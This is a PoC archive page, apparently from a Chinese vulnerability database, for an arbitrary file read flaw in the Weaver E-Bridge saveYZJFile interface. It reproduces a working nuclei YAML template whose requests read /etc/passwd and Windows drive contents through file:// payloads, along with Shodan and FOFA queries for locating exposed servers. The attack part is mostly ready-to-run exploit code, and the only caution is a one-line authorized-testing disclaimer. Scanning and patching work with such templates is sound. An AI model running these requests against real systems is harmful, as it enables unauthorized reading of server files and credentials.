---
title: 'weaver-ebridge-lfi: Weaver E-Bidge saveYZJFile - Local File Read'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: Weaver E Bridge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ebridge-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Vvflw61whg1ugJxLHyDHWf_mpR1_lprWhdeF1oQIRUrM24q26MXUZbdYaOV02asWtSj-aVt3S-x4dtyk48-qBPtiXb0yXKM5ldO7rPXh
references:
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://www.cnblogs.com/yuzly/p/13677238.html
- https://github.com/myh0st/scripts/blob/master/fanwei-ebridge-saveyzjfile-fileread.py
---

# weaver-ebridge-lfi: Weaver E-Bidge saveYZJFile - Local File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vvflw61whg1ugJxLHyDHWf_mpR1_lprWhdeF1oQIRUrM24q26MXUZbdYaOV02asWtSj-aVt3S-x4dtyk48-qBPtiXb0yXKM5ldO7rPXh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E Bridge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in the Weaver OA E-Bridge saveYZJFile interface. An attacker can read any file on the server through the vulnerability.

## PoC

```yaml
id: weaver-ebridge-lfi

info:
  name: Weaver E-Bidge saveYZJFile - Local File Read
  author: SleepingBag945
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in the Weaver OA E-Bridge saveYZJFile interface. An attacker can read any file on the server through the vulnerability.
  reference:
    - https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 4
    shodan-query: eBridge_JSessionid
    fofa-query: app="泛微云桥e-Bridge"
  tags: eBridge,weaver,oa,lfi,lfr,intrusive,vuln

http:
  - raw:
      - |
        GET /wxjsapi/saveYZJFile?fileName=test&downloadUrl={{path}} HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /file/fileNoLogin/{{idname}} HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      path:
        - file:///C:/&fileExt=txt
        - file:///etc/passwd&fileExt=txt

    stop-at-first-match: true
    skip-variables-check: true
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains_all(body_1,'id', 'filepath') && !contains(tolower(body), 'status\":\"error')"
          - "status_code_2 == 200 && contains(header_2, 'filename=')"
          - "contains(body_2, 'Program Files') || regex('root:.*:0:0:', body)"
        condition: and

    extractors:
      - type: regex
        name: idname
        internal: true
        group: 1
        regex:
          - '"id":"(.*?)"'
# digest: 4a0a004730450221008b9a83e63770885bd76e60c82b89f36f4ff4d44133a5ac476bddc6c8cb3921620220579ab8e57095763d278a4f71a642c46aa781b666950979c7ad829f6cba6c258f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-ebridge-lfi-weaver-e-bidge-saveyzjfile-local-file-read.yaml`](../../pocs/2025/2025_weaver-ebridge-lfi-weaver-e-bidge-saveyzjfile-local-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ebridge-lfi.yaml
- https://www.cnblogs.com/pursue-security/p/17775878.html
- https://www.saury.net/1350.html
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Bridge%20saveYZJFile%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://baizesec.github.io/bylibrary/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/%E6%B3%9B%E5%BE%AE/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-bridge%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://blog.csdn.net/qq_36197704/article/details/108980426
- https://c-hasel.github.io/2022/06/15/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96/
- https://www.cnblogs.com/yuzly/p/13677238.html
- https://github.com/myh0st/scripts/blob/master/fanwei-ebridge-saveyzjfile-fileread.py
